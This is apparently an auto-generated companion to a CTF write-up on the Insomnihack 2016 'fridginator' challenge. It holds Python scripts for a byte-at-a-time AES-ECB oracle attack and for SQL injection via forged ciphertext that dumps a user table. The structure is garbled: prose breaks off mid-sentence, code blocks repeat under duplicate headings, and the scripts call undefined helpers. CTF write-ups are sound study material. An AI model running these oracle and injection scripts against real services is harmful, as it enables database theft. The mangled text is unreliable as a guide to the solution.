# crypto 200 fridginator

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-104B3952CB6C5F6F`
> Repository: p4-team/ctf
> Original path: 2016-01-16-insomnihack/crypto_200_fridginator/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2016-01-16-insomnihack/crypto_200_fridginator/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `aes`
**Platform:** 2016 01 16 Insomnihack
**Difficulty:** 

## Description

My brother John just bought this high-tech fridge which is all flashy and stuff, but has also added some kind of security mechanism which means I can't steal his food anymore... I'm not sure I can survive much longer without his amazing yoghurts. Can you find a way to steal them for me? http://fridge.insomnihack.ch/

## Concept

My brother John just bought this high-tech fridge which is all flashy and stuff, but has also added some kind of security mechanism which means I can't steal his food anymore... I'm not sure I can survive much longer without his amazing yoghurts. Can you find a way to steal them for me? http://fridge.insomnihack.ch/

## Objective

Reproduce the documented solution for crypto 200 fridginator and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- PL
- PL (command 2)
- ENG version
- ENG version (command 2)

## Tools

python, file, john

## Phases

### analysis: PL

ENG Łączymy się ze wskazanym adresem. Trzeba zarejestrować swojego użytkownika. Zaczynamy od sprawdzenia co możemy zrobić. Możemy dodawać 'jedzenie' do lodówki, wyciągać swoje jedzenie, oraz wyszukiwać użytkowników i jedzenie. Ta ostatnia opcja wydaje się ciekawa, ponieważ oba pola wyszukiwania prowadzą ostatecznie do bardzo podobnej strony. Wyszukanie użytkownika 'aaa' redirectuje do: http://fridge.insomnihack.ch/search/c5c376484a22a1a196ced727b32c05ce706fa0919a8b040b2a2ba335c7c45726/ A wyszuka

```python
import requests
import time
import string

prefx_len = 7
sufx_len = 11

def encrypt(payload):
    sessid = 'ln8h6x5zwp6oj2e7kz6zd45hlu97q3yp'
    cookies = {'sessionid': sessid}
    cookies['AWSELB'] = '033F977F02D671BCE8D4F0E661D7CA8279D94E64EF1BD84608DB9FFA0FC0F2F4F304AC9CD30CDCC86788A845DF98A68A77D605B8BF768114D93228AACFB536DE3963E28F295D0C2D52138BA1520672BB1428B11124'
    url0 = 'http://fridge.insomnihack.ch/'

    base = requests.get(url0, cookies=cookies)
    text = base.text

    csrf = "<input type='hidden' name='csrfmiddlewaretoken' value='"
    start = text.find(csrf) + len(csrf)
    token = <REDACTED_SECRET>
    cookies['csrftoken'] = token

    url = 'http://fridge.insomnihack.ch/users/'
    resp = requests.post(url, data={'term': payload, 'csrfmiddlewaretoken': token}, cookies=cookies, allow_redirects=False)
    prefx = '/search/'
    loc = resp.headers['location']
    return loc[len(prefx):-1]

prefx = 'p' * prefx_len
known_suffix = ''
for i in range(sufx_len):
    content_len = 48 - prefx_len - len(known_suffix) - 1
    content = 'a' * content_len

    crypted = encrypt(content)
    crypted_chunks = chunks(crypted, 32)
    print crypted_chunks
    sought = crypted_chunks[-2]
    print 'sought', i, sought

    for c in [chr(x) for x in range(256)]:
        payload = content + known_suffix + c
        decrypted = encrypt(payload)
        decrypted_chunks = chunks(decrypted, 32)
        print decrypted_chunks
        result = decrypted_chunks[-2]
        if result == sought:
            print 'got', c
            known_suffix += c
            print known_suffix
            break
```

### analysis: PL (command 2)

ENG Łączymy się ze wskazanym adresem. Trzeba zarejestrować swojego użytkownika. Zaczynamy od sprawdzenia co możemy zrobić. Możemy dodawać 'jedzenie' do lodówki, wyciągać swoje jedzenie, oraz wyszukiwać użytkowników i jedzenie. Ta ostatnia opcja wydaje się ciekawa, ponieważ oba pola wyszukiwania prowadzą ostatecznie do bardzo podobnej strony. Wyszukanie użytkownika 'aaa' redirectuje do: http://fridge.insomnihack.ch/search/c5c376484a22a1a196ced727b32c05ce706fa0919a8b040b2a2ba335c7c45726/ A wyszuka

```python
def hack(query):
    parts = encrypt2(query)
    part = ''.join(parts)
    prfx = 'b15fd5ffdae30bbe81f2ba9ec6930473cce0dd7d051074345c5a8090ba39d24c'
    sufx = 'b9719c83f5ab5c0751937a39150c920d'
    return prfx + part + sufx 

def hack2(query):
    payload = hack(query)
    session = '16if76517xm5zvvwn0l09yq8hqwbgdi5'
    cookies = {'sessionid': session}
    cookies[
        'AWSELB'] = '033F977F02D671BCE8D4F0E661D7CA8279D94E64EFD0AA7BC023208F4937F97452EF3E07B21CF2698ED17FB3AE4D8A6166A17A44ACBC6810BEC0739D56BBE463F63CC54BC91275B57E8FE8CBB9B39F65DFAFFA27C1'
    url = 'http://fridge.insomnihack.ch/search/'
    r = requests.get(url + payload, cookies=cookies)
    return r.text

def hack3(query):
    return hack2(' union all select 1, (' + query + '), 3, 4, 5 union all select 1, 2, 3, 4, 5 from objsearch_user ')

import sys
print hack3(sys.argv[1])
```

### analysis: ENG version

We connect to address specified in task description. After registering our user, we check what we can do. We can add 'food' to fridge, took 'food' out, and search for users and food. Last option is particulary interesting, because both search fields directs us to the same page in the end. Searching for user named 'aaa' redirects us to: http://fridge.insomnihack.ch/search/c5c376484a22a1a196ced727b32c05ce706fa0919a8b040b2a2ba335c7c45726/ And searching for food called 'aaa' redirects to: http://fri

```python
import requests
import time
import string

prefx_len = 7
sufx_len = 11

def encrypt(payload):
    sessid = 'ln8h6x5zwp6oj2e7kz6zd45hlu97q3yp'
    cookies = {'sessionid': sessid}
    cookies['AWSELB'] = '033F977F02D671BCE8D4F0E661D7CA8279D94E64EF1BD84608DB9FFA0FC0F2F4F304AC9CD30CDCC86788A845DF98A68A77D605B8BF768114D93228AACFB536DE3963E28F295D0C2D52138BA1520672BB1428B11124'
    url0 = 'http://fridge.insomnihack.ch/'

    base = requests.get(url0, cookies=cookies)
    text = base.text

    csrf = "<input type='hidden' name='csrfmiddlewaretoken' value='"
    start = text.find(csrf) + len(csrf)
    token = <REDACTED_SECRET>
    cookies['csrftoken'] = token

    url = 'http://fridge.insomnihack.ch/users/'
    resp = requests.post(url, data={'term': payload, 'csrfmiddlewaretoken': token}, cookies=cookies, allow_redirects=False)
    prefx = '/search/'
    loc = resp.headers['location']
    return loc[len(prefx):-1]

prefx = 'p' * prefx_len
known_suffix = ''
for i in range(sufx_len):
    content_len = 48 - prefx_len - len(known_suffix) - 1
    content = 'a' * content_len

    crypted = encrypt(content)
    crypted_chunks = chunks(crypted, 32)
    print crypted_chunks
    sought = crypted_chunks[-2]
    print 'sought', i, sought

    for c in [chr(x) for x in range(256)]:
        payload = content + known_suffix + c
        decrypted = encrypt(payload)
        decrypted_chunks = chunks(decrypted, 32)
        print decrypted_chunks
        result = decrypted_chunks[-2]
        if result == sought:
            print 'got', c
            known_suffix += c
            print known_suffix
            break
```

### analysis: ENG version (command 2)

We connect to address specified in task description. After registering our user, we check what we can do. We can add 'food' to fridge, took 'food' out, and search for users and food. Last option is particulary interesting, because both search fields directs us to the same page in the end. Searching for user named 'aaa' redirects us to: http://fridge.insomnihack.ch/search/c5c376484a22a1a196ced727b32c05ce706fa0919a8b040b2a2ba335c7c45726/ And searching for food called 'aaa' redirects to: http://fri

```python
def hack(query):
    parts = encrypt2(query)
    part = ''.join(parts)
    prfx = 'b15fd5ffdae30bbe81f2ba9ec6930473cce0dd7d051074345c5a8090ba39d24c'
    sufx = 'b9719c83f5ab5c0751937a39150c920d'
    return prfx + part + sufx 

def hack2(query):
    payload = hack(query)
    session = '16if76517xm5zvvwn0l09yq8hqwbgdi5'
    cookies = {'sessionid': session}
    cookies[
        'AWSELB'] = '033F977F02D671BCE8D4F0E661D7CA8279D94E64EFD0AA7BC023208F4937F97452EF3E07B21CF2698ED17FB3AE4D8A6166A17A44ACBC6810BEC0739D56BBE463F63CC54BC91275B57E8FE8CBB9B39F65DFAFFA27C1'
    url = 'http://fridge.insomnihack.ch/search/'
    r = requests.get(url + payload, cookies=cookies)
    return r.text

def hack3(query):
    return hack2(' union all select 1, (' + query + '), 3, 4, 5 union all select 1, 2, 3, 4, 5 from objsearch_user ')

import sys
print hack3(sys.argv[1])
```

## Source

- Repository: `p4-team/ctf`
- Path: `2016-01-16-insomnihack/crypto_200_fridginator/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2016-01-16-insomnihack/crypto_200_fridginator/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
